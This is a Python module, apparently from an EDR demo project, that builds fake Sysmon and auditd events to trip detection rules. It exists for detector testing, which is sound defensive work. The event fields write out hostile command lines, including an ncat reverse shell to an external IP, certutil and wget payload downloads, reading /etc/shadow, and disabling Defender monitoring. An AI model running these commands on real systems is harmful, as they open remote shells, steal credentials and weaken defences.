"""
Poisoned log definitions — pre-crafted Sysmon events that deterministically
trip the EDR detectors in detection/rules.py.

WHY THIS EXISTS
---------------
The real telemetry chain (WinRM -> Sysmon -> agent/client.py -> ingest) is
fragile and needs the whole VM fleet online. These hand-crafted events let you
drive the detection pipeline directly: POST them to /api/ingest/json/{client_id}
exactly like a real client would, and the matching detector fires + an alert is
written to alerts.json. Nothing here is "faked" — the genuine detectors run.

Each virus_script key matches services.attack_log.VIRUS_MAP, and each event is
shaped to trip the SAME detector that VIRUS_MAP expects, so the Bubble Arena
(and any other consumer of /api/alerts) marks the attack CAUGHT.

Verified against detection/rules.py — see tests / the inline mapping table.
"""
from typing import Any, Dict, List

# Common, legitimately-located powershell path (single backslashes on purpose:
# the detectors split/regex on single "\\" characters).
_PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
_CMD = r"C:\Windows\System32\cmd.exe"
# A public IP that is NOT the TungTung demo IP (193.175.30.1) — so we never
# trigger the PySide6 popup detector on the server.
_EXT_IP = "45.77.12.9"


def build_events(virus_script: str, src_ip: str = "192.168.100.156") -> List[Dict[str, Any]]:
    """Return the poisoned Sysmon event(s) that trip the detector for `virus_script`.

    `src_ip` is stamped into the network event so the alert is traceable to the
    client bubble that "launched" it.
    """
    table: Dict[str, List[Dict[str, Any]]] = {
        # ---- T1071 -> "C2 Port Detector" (Sysmon EID 3, known C2 port 4444) ----
        "c2_beacon.py": [{
            "event_type": "sysmon", "event_id": "3",
            "EventData": {
                "Image": r"C:\Users\Public\beacon.exe",
                "SourceIp": src_ip, "SourcePort": "49712",
                "DestinationIp": _EXT_IP, "DestinationPort": "4444",
                "Protocol": "tcp", "Initiated": "true",
            },
        }],

        # ---- T1059.001 -> "Suspicious Command-Line" (EID 1, -EncodedCommand) ----
        "encoded_powershell.py": [{
            "event_type": "sysmon", "event_id": "1",
            "EventData": {
                "Image": _PS, "ParentImage": _CMD,
                # short b64 (<100 chars) so it does NOT also trip the obfuscation rule
                "CommandLine": "powershell.exe -NonInteractive -NoProfile -EncodedCommand SQBFAFgA",
            },
        }],

        # ---- T1547.001 -> "Registry Persistence" (EID 13, CurrentVersion\Run) ----
        "registry_persistence.py": [{
            "event_type": "sysmon", "event_id": "13",
            "EventData": {
                "Image": r"C:\Windows\System32\reg.exe",
                "TargetObject": r"HKU\S-1-5-21-100-200-300\Software\Microsoft\Windows\CurrentVersion\Run\EDRDemo",
                "Details": r"C:\Users\Public\beacon.exe",
            },
        }],

        # ---- T1105 -> "LOLBIN Abuse Detector" (EID 1, certutil -urlcache) ----
        "lolbin_certutil.py": [{
            "event_type": "sysmon", "event_id": "1",
            "EventData": {
                "Image": r"C:\Windows\System32\certutil.exe", "ParentImage": _CMD,
                "CommandLine": (
                    r"certutil.exe -urlcache -split -f http://" + _EXT_IP +
                    r"/payload.txt C:\Windows\Temp\payload.txt"
                ),
            },
        }],

        # ---- T1562.001 -> "AV / Defender Tampering" (EID 1, Set-MpPreference) ----
        "defender_disable.py": [{
            "event_type": "sysmon", "event_id": "1",
            "EventData": {
                "Image": _PS, "ParentImage": _CMD,
                "CommandLine": "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true",
            },
        }],

        # ---- T1027 -> "Obfuscated Command-Line" (EID 1, backtick obfuscation) ----
        "obfuscated_cmd.py": [{
            "event_type": "sysmon", "event_id": "1",
            "EventData": {
                "Image": _PS, "ParentImage": _CMD,
                # backtick run of >=4 (`i`n`v`o`k`e`) trips the tick heuristic, but
                # the literal "invoke-expression" never appears contiguously, so the
                # suspicious-command-line rule stays quiet — only obfuscation fires.
                "CommandLine": "powershell.exe -Command i`n`v`o`k`e`-`e`x`p`r`e`s`s`i`o`n",
            },
        }],

        # ---- T1003.001 -> "LSASS Access / Credential Dump" (EID 10) ----
        "lsass_access.py": [{
            "event_type": "sysmon", "event_id": "10",
            "EventData": {
                "Image": r"C:\Users\Public\proc.exe",
                "SourceImage": r"C:\Users\Public\proc.exe",
                "TargetImage": r"C:\Windows\System32\lsass.exe",
                "GrantedAccess": "0x1410",   # 0x1410 & 0x0010 -> read access -> dump
            },
        }],
    }
    return table.get(virus_script, [])


def all_scripts() -> List[str]:
    """The 7 supported virus scripts (same order as VIRUS_MAP)."""
    return [
        "c2_beacon.py", "encoded_powershell.py", "registry_persistence.py",
        "lolbin_certutil.py", "defender_disable.py", "obfuscated_cmd.py",
        "lsass_access.py",
    ]


# ===========================================================================
# LINUX (auditd) poisoned logs
# ===========================================================================
# The Windows events above are Sysmon-shaped. The Linux client (auditd) sends a
# completely different schema (schemas.logs.AuditLog), so attacks against the
# Linux node must be auditd-shaped to be realistic AND to trip the Linux
# detectors in detection/rules/linux_auditd.py.

LINUX_VIRUSES = [
    "linux_reverse_shell.sh",
    "linux_cred_dump.sh",
    "linux_cron_persist.sh",
    "linux_wget_payload.sh",
]


def build_auditd_events(virus_script: str, user: str = "1000") -> List[Dict[str, Any]]:
    """Return poisoned auditd event(s) that trip the matching Linux detector."""
    table: Dict[str, List[Dict[str, Any]]] = {
        # T1059.004 -> "Linux Reverse Shell"  (ncat reverse shell)
        "linux_reverse_shell.sh": [{
            "event_type": "auditd", "record_id": "poison",
            "event_types": ["SYSCALL", "EXECVE", "CONNECT", "PROCTITLE"],
            "exe": "/usr/bin/ncat", "exe_name": "ncat", "cwd": "/home/client",
            "user_name": user, "isUserSudo": True,
            "out_access_addr": _EXT_IP, "addr": _EXT_IP, "port": "4444",
            "proctitle": "ncat " + _EXT_IP + " 4444 -e /bin/bash",
        }],
        # T1003.008 -> "Linux Credential Access"  (read /etc/shadow)
        "linux_cred_dump.sh": [{
            "event_type": "auditd", "record_id": "poison",
            "event_types": ["SYSCALL", "EXECVE", "PATH", "PROCTITLE"],
            "exe": "/usr/bin/cat", "exe_name": "cat", "cwd": "/root",
            "user_name": user, "isUserSudo": True,
            "name": "/etc/shadow", "proctitle": "cat /etc/shadow",
        }],
        # T1053.003 -> "Linux Persistence"  (crontab edit)
        "linux_cron_persist.sh": [{
            "event_type": "auditd", "record_id": "poison",
            "event_types": ["SYSCALL", "EXECVE", "PROCTITLE"],
            "exe": "/usr/bin/crontab", "exe_name": "crontab", "cwd": "/home/client",
            "user_name": user, "isUserSudo": True,
            "proctitle": "crontab -",
        }],
        # T1105 -> "Linux Tool Transfer"  (wget remote payload)
        "linux_wget_payload.sh": [{
            "event_type": "auditd", "record_id": "poison",
            "event_types": ["SYSCALL", "EXECVE", "CONNECT", "PROCTITLE"],
            "exe": "/usr/bin/wget", "exe_name": "wget", "cwd": "/tmp",
            "user_name": user, "isUserSudo": True, "out_access_addr": _EXT_IP,
            "proctitle": "wget http://" + _EXT_IP + "/payload.sh -O /tmp/p.sh",
        }],
    }
    return table.get(virus_script, [])
